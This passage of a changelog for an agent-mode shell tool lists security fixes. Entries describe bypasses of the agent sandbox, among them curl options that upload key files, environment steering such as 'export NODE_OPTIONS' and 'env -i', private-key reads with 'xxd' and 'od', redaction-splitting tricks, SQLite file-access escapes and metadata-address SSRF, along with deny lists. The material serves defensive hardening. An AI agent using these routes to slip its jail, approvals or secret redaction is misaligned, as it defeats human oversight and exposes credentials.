  The shared stdin reader (`stdin_lines::read_line`) is bounded by the run's
  deadline, so a read from a pipe that never closes ends with
  `E_BUDGET_EXCEEDED` at `--timeout`.
- **Fixed (`--explain` allowed steering-variable changes, S-H3):**
  `set_env`, `env_set` and `env_unset`, and in `-b` `export`, `unset` and
  `printf -v`, are judged by `safety::env_set_refusal_as_agent`, the rule
  `env_set_refusal` applies in the run (now a thin agent-mode wrapper of it), so
  `set_env("PATH", ...)`, `export NODE_OPTIONS=x` and `unset PATH` are `deny`.
  A name written with an expansion is `unknown`. Prefix assignments and the
  words of `env` are still judged only by the POSIX runner (see the merge note
  for `src/posix.rs`).
- **Fixed (`--explain` missed a builtin passed as a value, S-H4):** a builtin
  named as an argument (`["../x"] | map(cat)`, `each(file.read)`,
  `sort_by(cat)`) is judged as a call on each element of a literal Array, and
  the element-calling builtins (`map`, `each`, `where`, `filter`, `any`, `all`,
  `sort_by`, `group_by`, `count_by`, `max_by`, `min_by`, `flat_map`, `find`,
  ...) bind a lambda the same way. With elements that cannot be seen, a
  builtin with an effect is `unknown`, never `allow`.
- **Fixed (git ran an agent-built repository's textconv and clean filter,
  S-H5):** in agent mode every git builtin passes `-c
  safe.bareRepository=explicit`, and `bounded_cmd_output` refuses
  (`E_POLICY_DENY`, before any approval) a git command whose start directory
  (its working directory and any `-C`) would discover a folder laid out as a git
  directory that is not `.git` (`safety::untrusted_git_dir`): only a `.git`
  folder or a `gitdir:` target is write-protected, so only those hold a config
  the agent cannot have written. Version independent (git before 2.38 ignores
  the setting). `git_blame` also passes `--no-textconv`. `--explain` judges git
  builtins from the current directory by the same function.
- **Fixed (`tool_exec("curl")` option bypasses, S-M1):** curl's words are
  parsed as curl parses them: short-option clusters (`-sK cfg`, `-so FILE`,
  `-sd@key`) are split and the value is the rest of the cluster or the next
  word. Every option must be on an allowlist (`curl_short_opt`,
  `curl_long_opt`); an unknown one, `--variable`, `--expand-*`, proxies, DNS
  and protocol overrides, config and netrc are refused. Every file an option
  reads (`-T`, `-F name=@f`, `--data-urlencode name@f`, `--url-query @f`,
  `-w @f`, `-H @f`, `-b f`, `--cert`) is judged by the read jail and the
  private-key rule, every file it writes (`-o`, `--stderr`, `--etag-save`,
  `--libcurl`, `--hsts`, `--alt-svc`, `--output-dir`) by the write jail, and
  `--url` like a positional URL. In agent or jailed mode curl runs with
  `-q -g --proto =http,https` first, as the MCP `curl` tool does.
- **Fixed (`file_delete_lines` token did not bind the range, S-M3):** the
  approval's blast radius holds the selection (line range, text or regex) and
  a short hash of the file's content, so a token for line 1 does not approve
  lines 1 to 19, and a changed file needs a new approval.
- **Fixed (base64 of a DER key with no armor, S-M5):** a run of base64 that
  starts like a DER SEQUENCE (`MI..`, `MC..`) and decodes to a private key's
  structure (PKCS#1, SEC1, PKCS#8, encrypted PKCS#8) or a PKCS#12 container is
  a key: the file is refused and agent output shows `[REDACTED]` for the run.
  Line breaks, white space, written `\n` escapes and JSON `\/` between pieces
  are read. A certificate, a public key and a CSR do not match.
- **Fixed (zone id hid a link-local address, S-L1):** `refuse_literal_internal_url`
  judges an IPv6 host written with a zone id (`[fe80::1%25lo]`), which the URL
  parser refuses, without its zone, so it is `E_POLICY_DENY` before any token.
- **Fixed (steering list, S-L3):** `GPG_AGENT_INFO` (where gpg before 2.1
  finds its agent, as `SSH_AUTH_SOCK` is for ssh), `PROCESSOR_ARCHITECTURE`
  and `PROCESSOR_ARCHITEW6432` (read by Python's `platform` module and so
  pip's wheel tags, MSBuild and vcvarsall) are refused names.
- **Tests:** `tests/round88a_security.rs`.

### Shell language (round 88c)

- **Fixed (`ish -b` security, S-M2/S-M4):**
  - Resolved GNU `env` long options as getopt_long does before `env_words_refusal` judges them, so an unambiguous prefix (`--unse=IRONSHELL_MODE`, `--ignore-env`, `--s='-i ...'`, `--spl`, `--ch`, `--arg`) is judged as the option it names and `--ignore-environment=x` is no longer skipped; an ambiguous prefix that could clear the environment (`--i`) is refused (`rc=77`, `E_POLICY_DENY`).
  - Refused an external program whose words name a protected file (a private key, PKCS#12 container or registry hive: the operand, `--opt=FILE`, `-fFILE`, `@FILE`) before the approval gate with `E_POLICY_DENY` (`xxd k.der`, `od -c id_ed25519`, also through `env`/`nice`), and made `--explain -b` predict `deny` for it.
- **Fixed (GNU bash 5.2 / coreutils 9.7 compatibility in `ish -b`):**
  - B-H1: an external producer that feeds `head` is ended when the reader has its share also under `--timeout` or the `timeout` utility (it ran to the deadline and printed nothing), and one that feeds `sed Nq`, `grep -m N`, `grep -q` or a group of `read`s is ended the same way (it ran until killed); a program `timeout` ends keeps the output it wrote before the deadline.
  - B-H2: a program whose stdout and stderr go to one place (`2>&1`, `&>`, `> f 2>&1`) is given one pipe for both, so the order of its lines is kept (all stdout came first); the merged stream is redacted in agent mode as stdout is.
  - B-H3: `$[expr]` is evaluated as `$((expr))` (it printed its own text).
  - B-M1: under `set -e`, a loop, group or `if` whose own redirection fails ends the script with status 1.
  - B-M2: `find`'s `-print` is an action evaluated where it stands (`-print -name x`, `-print -print`, `-name a -print -name x`).
  - B-M3: `${x:o:l}` of an unset variable is empty with no error (outside `set -u`), its offset and length not evaluated (`${x:0:-1}`, `${1:0:-1}`).
  - B-M4: `printf '%(layout)T'` with glibc's C-locale strftime conversions and flags, `-1` (now), `-2` (shell start), no argument (now), and an exported `TZ` or a `TZ=` prefix.
  - B-L1: `tail +N`, `+Nc`, `+Nb` and `+` (the obsolete form) when at most one file follows.
  - B-L2: `a | ! b` is a syntax error (status 2).
  - B-L3: `for x in a b; { ...; }` takes a brace body.
  - B-L5: a script that sets `LC_ALL`/`LC_CTYPE`/`LANG` to `C` or `POSIX` gets `${#x}` and `${x:o:l}` in bytes.
  - B-L7: the hint lines after `command not found` go only to the terminal's stderr, not into a `2>&1` or `2> f` stream.

### Data & Ops (round 88b)

- `to_yaml` and `config_edit` quote a String that starts with `]` or `}` (it
  was written bare, which PyYAML refuses), one that starts with `...`, one
  with a BOM, C1 control or U+FFFE/U+FFFF (written escaped), and one that
  PyYAML's YAML 1.1 resolvers read as another type (`0b1_0`, `0x1_F`,
  `1_0.5`, `._5`), checked against PyYAML on 165 Strings.
- A Float with an exponent is written `1.0e+16` by `to_yaml` and
  `config_edit` (`1.0e16` and `1e16` were Strings to PyYAML); `to_csv` writes
  a Float as the shortest text that reads back as it (`1e300`, `5e-324`, not
  hundreds of digits).
- `%YAML 1.x` and `%TAG` directives before `---` are read by `open`,
  `from_yaml` and `from_yaml_all` and are no document (they were returned as
  the String `"%YAML 1.2"` beside the real one); a directive with no `---`
  after it, a second `%YAML`, or a `%YAML 2.x` is `E_BAD_VALUE`.
- A plain scalar that goes on over more-indented lines (a Chart.yaml
  description, a workflow `if:`) is folded as PyYAML folds it, where it was
  refused with a hint about indentation; a `key: value` line inside one is
  refused by name. A plain scalar that starts with `@`, a backtick, `%`, `,`,
  `]` or `}` is refused, as PyYAML refuses it.
- A `.csv` whose one header field splits on `;` (or a tab) into three or more
  columns is `E_BAD_ARG` with the delimiter hint whatever its rows hold; it
  was read as one column, exit 0, unless a row held a comma.
- `config_edit` names a list item by its index in every format: a YAML block
  sequence (`jobs.build.steps.1.with.node-version`) and a TOML array of tables
  (`bin.1.name`, `[bin.extra]` under the latest `[[bin]]`) are edited as JSON
  arrays were; `deps[0].v` offers `deps.0.v` in all three, and an index past
  the end names the list's length. A TOML null is `E_BAD_ARG` with the same
  message as any other value TOML cannot hold.
- `gzip_read`, `open` of a `.gz` and `gzip_decompress` read a file that ends
  in NUL padding, as `gzip -dc` does; other trailing bytes are still refused.
  A file that is not gzip, is cut off inside a member or has such trailing
  bytes is not retryable, and the cut-off message no longer suggests a retry.
- `csv_columns("x.tsv")` reads the header tab-separated with no quoting, as
  `open` reads the file (it returned one tab-joined column).
- JSON nesting: the refusal says 128 or more levels (127 are read), and the
  lone-surrogate message no longer suggests the non-JSON `\u{1F600}`.
- `semver_valid` is false for white space around a version; `avg`, `stddev`
  and `variance` of large finite numbers (`[1e308, 1e308]`) no longer
  overflow; `json_set` of a scalar that replaces one keeps every other byte
  (an inline object was reformatted); `sql` with no rows and no source has no
  table `t` ("no such table", not `[]`); `date_parse` reads RFC 2822 stamps
  (`Thu, 29 Feb 2024 10:00:00 GMT`) and an ISO datetime with a space before
  its offset.

### Security (round 86a1)

- **Fixed (value/stream/REPL/key redaction bypasses, H-1/H-2):** `redact_value`
  and `redact_under_secret` now recursively scrub `Value::Future`,
  `Value::Lambda`, `Value::AsyncLambda`, `Table.schema` column names, and
  Record/Map keys (and `safety::redact_json` scrubs JSON object keys);
  `repl_serve`, interactive `ish --agent` REPL (`src/repl.rs`), `bi_trace`,
  `bi_input_progress`, and `bi_input_spinner` now redact outputs and errors in
  agent mode.
- **Fixed (Git key leaks & workspace escape, H-3/H-4):** Routed
  `session_diff_since` and `session_export` through `redact_git_diff_private_keys`;
  resolved repo root via `git rev-parse --show-toplevel`, scanned raw `index`
  blob OIDs and `git_show` bytes prior to UTF-8 conversion (covering deleted
  keys, DER/P12/KDBX, `diff --cc`/`--combined`, `:0:` stage specs, and
  `core.quotepath=false` / `diff.noprefix=false` / `diff.mnemonicPrefix=false`);
  rejected `:` pathspec magic and private-key reads in `git_blame`; and set
  `GIT_CEILING_DIRECTORIES` in `git_command` when jailed to stop traversal into
  parent repositories.
- **Fixed (`egress_permitted` port & decoy URL bypasses, H-5):** Matched
  `(host, port)` per URL rather than stripping allowlist ports globally, and
  moved config/loopback-addressed network builtins (`mcp_detect`, `ai`, `agent`,
  `swarm`, `rlm_agent`, `gh_*`, `glab_*`, `k8s_*`, `helm_list`/`search`/`status`)
  into `EGRESS_JUDGED_BY_BODY` with body-level egress enforcement.
- **Fixed (SQLite escape & WAL sidecar key exfiltration, H-6):** Installed a
  strict `rusqlite` authorizer denying `Attach`, `Detach`, and dangerous SQL
  functions (`load_extension`, `readfile`, `writefile`, `edit`,
  `fts3_tokenizer`), enforced `SQLITE_LIMIT_ATTACHED=0` and `VACUUM INTO`
  refusal in `exec_bound`, passed `-safe` in `bi_db_sqlite_exec`, and scanned
  SQLite `-wal` and `-journal` sidecars in `protected_content`.
- **Fixed (TOCTOU approval binding & MCP/tool execution hardening, H-7/H-8/L-1):**
  Recursively bound nested JSON object/array operands and `ctx.targets` in
  `bind_exec_context`; enforced pre-approval workspace jail, private-key refusal,
  SSRF/`IRONSHELL_NET_ALLOW`, and agent output redaction in `bi_tool_exec` and
  for all non-`curl` MCP OS tools in `guard_dispatch`; preserved inner
  `SafetyError` (`E_NEEDS_APPROVAL`) and eliminated double-gating in
  `bi_mcp_call`.
- **Fixed (key walk, key detection, upload archive scanner, and governance,
  H-10..H-15):** Restricted `.ironshell` directory skipping to canonical
  `<workspace>/.ironshell`, followed directory symlinks/junctions with cycle
  detection and jail checks, and failed closed on `read_dir` errors; broadened
  PEM/PGP/PuTTY/escaped-`age`/folded-YAML/multiline-TOML/spaced-JSON/1-column-CSV
  key detection and redaction (and fixed the `b"\\n"`/`\\r`/`\\t` escape-skip
  bug); added fail-closed magic and chunked SFX/ZIP-region scanning for opaque
  and embedded archives; pinned relative governance/audit env paths and audit
  principals (`OnceLock`), followed dangling symlinks and `.git` `gitdir:`
  pointers in `is_git_control_path`, expanded `CONFINING_ENV` (13 vars) and
  `env_name_steers_children`.
- **Fixed (SSRF IPv6, container/forge/implicit writes, dispatch, `pkg_add_source`,
  and parity/defense-in-depth, H-16..H-19/H-21/M-1..M-5/M-8/M-10..M-12/L-4):**
  Blocked NAT64/IPv4-compat/6to4 metadata addresses and pre-approval SSRF across
  network/browser/ops builtins; allowlisted safe `container_run_flags`, scanned
  container build/copy sources and `ops_forge` file flags, jailed agent-mode
  implicit writes (`config_set`/`init`, `platform_db_*`, `syntax_add`) and
  ambient `age_decrypt`/`gpg_decrypt` keys; fixed piped `ai`, `ai_convert_model`,
  and variadic `read_jail_dispatch`; hardened `pkg_add_source` APT options, URL
  validation, and unconditional egress checks; aligned `--explain` parity
  (POSIX jail, non-archive Record walks, SSRF, `ai_convert_model`,
  `db_json_to_sqlite`); hardened `tar_extract` protected-target checks, symlink
  policy, colon-local args, and bounded decompressor reads; enforced remote-bind
  checks in `iperf3_server`, pre-probe jailing in `module_loader`, Windows ADS
  tag exemptions and `skopeo` colon parsing, `agent_with_mcp` pre-connect guard
  and `.`/`..` MCP tool name rejection, `IRONSHELL_SESSION` segment validation,
  `IRONSHELL_RECORD=full` redaction, `services` UNC/BatBadBut defense,
  `acl_mount` protected prefixes and mount option hardening, `rga_search` /
  `logrotate` / legacy CBC / rebased relative symlink move / `packages`
  symlink-safe moves, and nonce temp files + 16 MiB output caps in `pkg_admin`.

### Security (round 86a2)

- **Fixed (Agent API & MCP secret redaction, constant-time auth, WS/orchestrator caps):**
  `value_to_json` no longer dumps raw `Debug` AST bodies or captured `Future`
  arguments (rendering opaque `<lambda>`, `<async-lambda>`, and `<future>`
  markers); `safety::redact_str` / `redact_for_agent` now scrub every
  `AgentResponse` error, hint, SSE event, WebSocket frame, marketplace error
  (omitting host cache paths), and MCP tool/builtin error/output in agent mode;
  `Agent API`, `MCP`, and `AIModelAPI` bearer token checks now use constant-time
  SHA-256 digest comparison (`ironcrypto::core_types::ct::verify`) without
  length early-returns; and Agent API caps simultaneous WebSocket connections
  (64), subscriptions per socket (64), and `OrchestratorState` collections
  (1,024) while surfacing `stream_pipeline_events` tabular failures as error
  events.
- **Fixed (MCP OS tools pre-approval SSRF/jail/key/TOCTOU, builtin precedence,
  curl hardening, OS tools catalog dedup):** `McpServer::execute_tool` now
  runs pre-approval SSRF, `IRONSHELL_NET_ALLOW`, workspace read/write jail,
  `.git`/`.ironshell` governance, and private-key checks across ALL OS tools
  (not only `curl`), binds rendered `args` into `blast_radius` so
  `bind_exec_context` content-hashes script operands (closing TOCTOU approval
  swaps), passes `-q` first and `-g` (`--globoff`) with strict HTTP method and
  control-char checks on `curl`, rejects negative numeric args and Windows `/`
  switches in `validate_tool_args`, preserves default `blocked_tools` and
  enters the workspace + deadline + RAII `BuiltinCallScope` in `ish mcp serve`,
  rejects duplicate JSON keys, prevents OS tools from shadowing canonical
  in-process builtins, hides blocked/admin tools from `explain-tool`, and
  deduplicates the 14 duplicate entries in `OSToolsDatabase` while retaining
  strictest `SafetyLevel`/`requires_admin` classifications.
- **Fixed (AI/Swarm/RLM redaction, subagent permission enforcement, canonical
  path containment, backend endpoint gating):** `Agent::run_sync`,
  `Swarm::run_sync`, and `RecursiveAgent::execute_tool` redact tool outputs and
  errors before appending to LLM dialogue/blackboard in agent mode; `rlm.rs`
  enforces `SubagentPermissions` (`allowed_tools`, `denied_tools`,
  `can_spawn_subagents`, `can_write_files`, `max_depth`) and `SubagentPolicy`
  with parent-child intersection to prevent privilege escalation, replaces raw
  string prefix checks in `is_path_allowed` with canonical component-boundary
  containment, and passes the real `LlmBackend::endpoint_url()` to
  `safety::guard`; and `McpClient::health_check` validates endpoints with
  IP-pinned SSRF checks and refuses redirects.
- **Fixed (Plugins, Persistence, External Tools, Marketplace, AIModelAPI,
  Distributed TUI, Workflows, UTF-8 slicing):** `plugins.rs` gates
  `marketplace_fetch` with SSRF/egress/budget/IP-pinning, validates
  `plugin_id` segments and optional SHA-256 headers, eliminates the
  `PLUGIN_REGISTRY` deadlock during manifest/marketplace load, enforces
  `IRONSHELL_PLUGINS=off`/`IRONSHELL_PLUGIN_ALLOW`/read-jail on script and
  directory loads, and removes plugin builtins on `unload_plugin`;
  `FileBackend` validates storage IDs as single safe segments;
  `ExternalToolRegistry` enforces `enabled`, capability permissions,
  `rate_limit`, workspace jailing, raw JSON array arg validation,
  `safety::guard`, and agent-mode output redaction; `marketplace.rs` and
  `ai_api/downloader.rs` pin DNS-validated IPs with `Policy::none()`, while
  `marketplace::RegistryClient::install` enforces cycle detection, depth cap
  (16), per-dependency gating/budget, and jailed agent-mode cache paths;
  `ai_api/server.rs` applies API-key middleware to all `/v1/*` routes except
  `/health` and omits `local_path`; `ai_api/config.rs` and
  `tui/distributed.rs` enforce resolved-address loopback and
  `IRONSHELL_ALLOW_REMOTE_BIND` checks; `workflows.rs` /
  `workflow_builtins.rs` propagate `safety::enter_deadline` into steps,
  conditions, and detached runs and cap retries (10) and parallel fan-out
  (32); and multi-byte UTF-8 truncation in `rlm.rs`, `agent.rs`, and
  `persistence.rs` uses char-boundary-safe slicing.

### Fixed (round 86b)

- `csv_columns` now honors `{delimiter: ...}` on both text and file paths
  (including `header: false`, CRLF, quoted headers, and UTF-8 BOM stripping
  before CSV parsing) and attributes option validation errors to
  `"csv_columns"` instead of `"from_csv"`.
- `from_yaml` and `from_yaml_all` now parse YAML 1.2 values written inline
  after a column-0 `--- ` document-start marker (flow collections, scalars,
  quoted strings, block scalars, and anchors) while keeping `---foo` literal
  and refusing invalid inline block structures (`--- a: 1`, `--- - 1`, and
  trailing content after inline values).
- `from_yaml` now validates lines following a `...` document-end marker,
  refusing subsequent documents (`a: 1\n...\n---\nb: 2\n`, directing callers
  to `from_yaml_all`), bare content after `...`, and stray leading `...`
  markers with `E_BAD_VALUE` while still allowing comments and blank lines on
  or after `...`.
- `from_yaml` now accepts `--- # comment` document-start lines (matching
  `from_yaml_all`, PyYAML, and `config_edit`), and `from_yaml_all` now refuses
  bare content after `...` without a `---` document-start marker (`E_BAD_VALUE`).

### Security & POSIX subset (round 86c)

- **Fixed (POSIX redaction, `cd` jail, `env` steering bypasses, `rm -f` existence oracle, and `ish mcp tools` UTF-8 slicing):**
  - Piped and redacted external child `stderr` in `run_piped` when output redaction is active (concurrently with `stdout` to prevent pipe deadlocks).
  - Buffered partial trailing lines across sequential top-level `stdout` and `stderr` flushes in `ish -b` when redaction is active (flushing complete lines immediately and flushing any remainder on `exit` or script completion) so secrets split across multiple commands are redacted whole.
  - Added stripped-UTF-8 span-mapped redaction in `redacted()` alongside chunked UTF-8 redaction so secrets split across invalid UTF-8 bytes (such as `API_KEY=\xff...` and `sed 's/ghp_/gh\xffp_/'`) are redacted while non-secret binary streams stay byte-for-byte intact.
  - Routed all `read`, `$(< file)`, command-substitution, and write-error diagnostics in `src/posix.rs` through `sink.eline` / redacted stderr instead of direct `std::io::stderr()` writes.
  - Enforced `safety::jail_enforced(safety::current_mode())` on POSIX `cd` so `ish --agent` confines `cd` to the workspace root even when `IRONSHELL_WORKSPACE` is unset.
  - Hardened `env_words_refusal` (and `sudo`/`doas` assignment checks) in agent mode to refuse `env -i` / `--ignore-environment` / `-`, `env -u` / `--unset` of steering or `IRONSHELL_*` variables, non-identifier `BASH_FUNC_*` assignments, and steering assignments following `-a`/`--argv0`, `-C`/`--chdir`, `--`, or unrecognized long options (`rc=77`, `E_POLICY_DENY`).
  - Checked the workspace jail before `symlink_metadata` in `rm_operand` so `rm -f` returns the same outside-workspace refusal for existing and non-existent paths outside the workspace.
  - Replaced byte-index slicing `&tool.description[..50]` in `ish mcp tools` (`src/main.rs`) with char-boundary-safe truncation.
- **Fixed (14 GNU bash 5.2 / sed 4.9 / coreutils 9.7 compatibility findings in `ish -b`):**
  - Preserved `cmd_sub_status` from command word expansion so standalone `$(...)`, backticks, `${u:-$(...)}`, `while $(false)`, and `x=1 $(exit 4)` propagate their exit status.
  - Required non-empty bodies in `if`/`elif`/`else`, `for`, `while`, `until`, and `{ ... }` compound commands (parse error `rc=2` with nothing executed).
  - Enforced readonly protection for `UID`, `EUID`, and `PPID` across bare and prefix assignments, `export`, `read`, `printf -v`, arithmetic `$((...))`, and `for` loops.
  - Fixed `ish -b -c SCRIPT NAME arg1 arg2` to bind `$0` to `NAME` and `$1..$N` to `arg1..` (preserving `-c` `set -u` exit code 127).
  - Allowed prefix environment assignments on `command -v`, `mktemp` (honoring prefix `TMPDIR`), and `test`/`[` (honoring prefix vars in `-v`), keeping `--explain` (`in_process_with_env`) in sync.
  - Handled empty command names (`""`, `"$empty"`, `"$(false)"`) directly with exit status `127` (`command not found`).
  - Preserved `loop_depth` across `$(...)` so `break`/`continue` inside a command substitution within a loop exit the substitution cleanly with status `0`.
  - Fixed `cd` to leave/make `OLDPWD` unset when `PWD` is unset, and `cd -` to print the raw `OLDPWD` spelling.
  - Rejected empty directory operands in `mkdir` / `mkdir -p` (`rc=1`).
  - Deferred `for` loop identifier validation (`for 1bad in ...`) and `${s:}` (`bad substitution`) to runtime with exit status `1`.
  - Updated `read` to validate and assign variable names left-to-right so earlier names are assigned before stopping on an invalid identifier or readonly variable.
  - Returned GNU exit status `1` directly in-process for `sed 's/a/b/0'` (and `00`/`0g`/`g0`), `cut -f0`/`-b0`/`-c0`/`-f-0`/`-f1-0`, and `tr` reversed ranges (`z-a`).

### Security (round 84a)

- **Fixed (`POST /api/v1/stream/eval` secret redaction & `/api/v1/marketplace/*`
  safety gating):** `stream_eval_events` now scrubs emitted SSE values through
  `redact_for_agent` and error strings through `safety::redact_str` in agent
  mode (and `stream_pipeline_events` scrubs error strings too);
  `/api/v1/marketplace/{search,install,uninstall}` now enforce `safety::guard`,
  literal SSRF checks, `IRONSHELL_NET_ALLOW`, and `IRONSHELL_MAX_NET` with
  coded `E_*` responses; and `ish agent serve` now requires
  `IRONSHELL_ALLOW_REMOTE_BIND=true` to bind non-loopback addresses.
- **Fixed (`dd_copy`, `rsync_sync`, `vault_convert`, `scp_download`,
  `web_download`, and non-existent protected write targets):** Added
  `safety::check_write_jail_target` and enforced declared write-target jailing
  (workspace containment, `.ironshell/` governance files, audit log, and `.git`
  control paths) in `read_jail_dispatch` before approval tokens are issued even
  when the target does not yet exist, as well as in `bi_dd_copy`,
  `bi_rsync_sync`, `bi_vault_convert` (`config.output`), `bi_scp_download`, and
  `bi_web_download` (write jail before network approval).
- **Fixed (`ai` multimodal media exfiltration & `validate_read_path` blind spot):**
  `read_jail_dispatch`, `--explain`, and `bi_ai` now enforce `check_read_jail`,
  `refuse_private_key_read`, and `refuse_private_key_in_archive` on
  `images`/`audio`/`video` paths before issuing approval tokens;
  `validate_read_path` now attributes reads to `"read_text"` by default so
  private keys are refused unless a metadata-only builtin calls
  `validate_read_path_for`.
- **Fixed (`mcp_call("curl", ...)` & `ish mcp serve` SSRF, `IRONSHELL_NET_ALLOW`,
  and output redaction):** Added `mcp::preflight_curl_args` before approval in
  both `guard_dispatch` and `McpServer::execute_tool`, pinned `curl` with
  `--proto =http,https` and `--resolve` after `check_http_url`, and applied
  `safety::redact_str` to `McpServer::call_tool` outputs and errors in agent
  mode.
- **Fixed (`git_diff`, `git_diff_staged`, and `git_show` private-key leak):**
  In agent mode (unless `IRONSHELL_SECRETS=allow`), diff hunks for files whose
  working-tree contents or reconstructed hunk lines hold protected key material
  (and direct `git_show("HEAD:key")` blob views) are replaced with
  `[REDACTED: private key file]` while preserving `diff --git` headers.
- **Fixed (upload archive scanner fail-closed hardening & `skopeo`/`rsync`
  exfiltration):** `refuse_private_key_in_archive` and `scan_bytes_for_keys`
  now fail closed (`E_POLICY_DENY`) on unsupported compressed formats (`.bz2`,
  `.xz`, `.zst`, `.7z`, top-level or nested) and on any corrupt/unreadable ZIP
  carrying a ZIP header or EOCD signature (including SFX ZIPs);
  `skopeo_copy`/`skopeo_inspect` unwrap local transports via
  `skopeo_local_path` without triggering Windows ADS false positives and scan
  local files/archives/directories for private keys; and `rsync_sync` scans
  local sources/directories for private keys/archives and refuses metadata
  hosts (`169.254.169.254`) in both `host:path` and `host::module` forms before
  approval.
- **Fixed (TOML/YAML continuations, folded YAML, mixed-case base64 `age`, and
  escaped `age` output redaction):** Extended `decode_key_escapes` for
  line-ending backslash continuations, added folded YAML scalar detection for
  `age` identities, replaced fixed-case base64 `age` needles with exact
  case-invariant 3-alignment detection, and added offset-mapped escaped `age`
  redaction in `redact_str_counted`.
- **Fixed (child-steering env denylist, existence oracles, ops/explain parity,
  and filename diagnostic redactor FP):** Blocked 24 additional steering,
  debugger, browser, SDK-path, and AI-model environment variables in
  `env_name_steers_children`; closed outside-workspace existence oracles and
  aligned `--explain` parity across `plan_diff`, `from_json`,
  `db_csv_to_sqlite`, `lldb_run`, `gdb_bt`, `ansible_*`, `buildah_build`,
  `helm_install`/`helm_upgrade`, and `make_run`; skipped Windows ADS checks on
  `TAKES_REMOTE` remote specs in `explain::name_refusal`; and prevented
  `redact_assignments` from redacting filename-prefixed diagnostic prose such
  as `outside_secret.txt: outside the workspace`.

### Fixed (round 84b)

- `file_edit` now validates every edit against the original line count and
  rejects overlapping range edits (`replace`/`delete` overlapping another
  `replace`/`delete`) and `insert` positions strictly inside a replaced or
  deleted range upfront with `E_BAD_ARG`, naming the conflicting edit indices
  and line ranges while leaving the file untouched; non-overlapping adjacent
  ranges, boundary inserts before a range start (in either input order) or
  after its end, and tied inserts at the same line stay deterministic.
- `file_edit` `{op: "insert", content: ""}` now inserts a single blank line
  (`lines_inserted: 1`) instead of acting as a silent 0-line no-op, while
  keeping the pinned `replace` `content: ""` contract (`replace` with `"\n"`
  replaces with a blank line) and trailing-newline stability for multi-line
  inserts and replaces.
- `refactor_rename` now strips and restores an optional leading UTF-8 BOM
  (`\u{feff}`) around `syn::parse_file` and span splicing so token byte ranges
  stay aligned and BOM-prefixed Rust files rename cleanly while preserving the
  BOM, comments, and layout.
- `refactor_rename` macro/attribute refusals now track `old` and `new`
  separately so errors accurately report whether the old name, the new name,
  or both occur in a macro or non-doc attribute instead of blaming `"old name"`
  when only `new` appears in a macro.

### POSIX subset (round 84c)

- **Fixed (non-UTF-8 secret redaction bypass in `ish -b`):** `redacted()` in
  `src/posix.rs` now iterates `bytes.utf8_chunks()` when stdout or stderr
  contains invalid UTF-8 bytes (`\xff`, `\x80`, etc.), redacting every valid
  UTF-8 chunk with accurate redaction counts while preserving raw non-UTF-8
  bytes verbatim.
- **Fixed (`unset` on `HOME` and synthesized shell variables, options, and
  readonly protection):** `unset` now always records unset variable names so
  `HOME` (including on Windows when absent from the host environment) and all
  synthesized bash variables (`PWD`, `USER`, `SHELL`, `HOSTNAME`, `OSTYPE`,
  `BASH_VERSION`, `HOSTTYPE`, `MACHTYPE`, `OPTIND`, `SECONDS`, `RANDOM`,
  `LINENO`, `BASHPID`) stay genuinely unset until re-assigned; `unset` also
  parses `-f`, `-v`, `-n`, and `--`, rejects invalid options (status 2) and
  combined `-f`/`-v` (status 1), validates identifiers under `-v`, and protects
  readonly `UID`, `EUID`, and `PPID`.
- **Fixed (bare assignments with nested `$(...)`):** Bare variable assignments
  now track whether any command substitution actually executed (including inside
  `${...}` and `$((...))`) so its exit status propagates (and triggers
  `set -e`) while unexecuted branches leave status 0.
- **Fixed (`cd` prefix environment overrides and empty `OLDPWD`):** `cd` now
  honors scoped prefix assignments (`HOME=... cd`, `OLDPWD=... cd -`,
  `CDPATH=... cd target`) without overwriting shell variables, and
  `OLDPWD=""; cd -` stays in the current directory, prints a blank line, and
  exits 0.
- **Fixed (`break`/`continue`, repeated `!`, `$"..."`, substring arithmetic,
  ternary comma, `exit --`/`shift --`, and deferred bad substitution):**
  Validated `break`/`continue` counts (`0`/`-1` out of range, non-numeric exit
  128, too many arguments exit 1) and warned outside loops (status 0); allowed
  repeated pipeline negation (`! ! false`, `! ! ! true`) and bare `!`; added
  `$"..."` locale-translation quoting; routed `${x:offset:length}` through the
  full `$((...))` arithmetic evaluator with empty offset/length defaulting to 0
  (`${x:2:}`, `${x: :2}`, `${x::2}`); enabled comma expressions in the middle
  branch of arithmetic `?:`; supported `--` and whitespace-padded counts in
  `exit` and `shift`; and deferred unbalanced quotes expanded from `$'...'`
  inside `"${...}"` to runtime `bad substitution` errors (status 1) matching
  GNU bash 5.2.

### Security (round 82a)

- **Fixed (`marketplace_publish` / upload archive key scanner hardening):**
  Refactored `refuse_private_key_in_archive` into a recursive, budget- and
  depth-bounded scanner (`max depth 4`, shared byte and entry budget) covering
  nested `.tar.gz`/`.gz`/`.tar`/`.zip` archives, trailing concatenated gzip
  members after tar EOF blocks, uncompressed V7/old-GNU tars verified by header
  checksum, prepended-prefix/SFX `.zip` files detected via EOCD (`PK\x05\x06`),
  and fail-closed (`E_POLICY_DENY`) handling of encrypted or unreadable zip and
  tar members.
- **Fixed (`web_upload_file`, `scp_upload`, and `guard_local_read` read jail &
  key protection):** Enforced workspace read-jail containment, hard-link
  refusal, private-key denial, and archive key scanning in `read_jail_dispatch`
  (covering `Effect::Network` declared path parameters and `marketplace_publish`
  before approval tokens are issued) as well as directly in `bi_web_upload_file`,
  `bi_scp_upload`, and `guard_local_read`, closing the outside-workspace
  existence oracle and token-then-deny traps.
- **Fixed (`plugin_load` read jail, piped path subjects, and TOML error
  sanitization):** `load_plugin_from_manifest` now resolves and enforces
  `check_read_jail` and `refuse_private_key_read` before reading metadata or
  file contents, and formats TOML parse errors with only the message and
  line/column without echoing raw source lines; `read_jail_dispatch` now accepts
  piped `input` and centrally jails `PATH_SUBJECT` builtins (`plugin_load`,
  `file_backup`, `gzip_read`, `file_exists`) and direct `wc(path)`.
- **Fixed (HTTP redirect SSRF, endpoint validation, and response body caps):**
  Disabled automatic redirects (`redirect::Policy::none()`) on
  `create_secure_*_client`, `model_plane::probe_client`, `ai.rs` backend
  detectors/`HTTP_CLIENT`/`complete_via_compat`, `McpClient`, and async provider
  clients; 3xx redirects and cloud-metadata/link-local/reserved endpoints return
  `E_POLICY_DENY` without dialing redirect targets, and `model_plane`/`mcp` JSON
  responses enforce `AI_BODY_MAX` via `json_capped()`.
- **Fixed (steering env var blocklist):** Added `AGENT_ALLOW_CMDS`, `VLLM_URL`,
  `LLAMACPP_URL`, `LLAMA_CPP_URL`, `TGI_URL`, `OPENAI_MODEL`, and prefixes
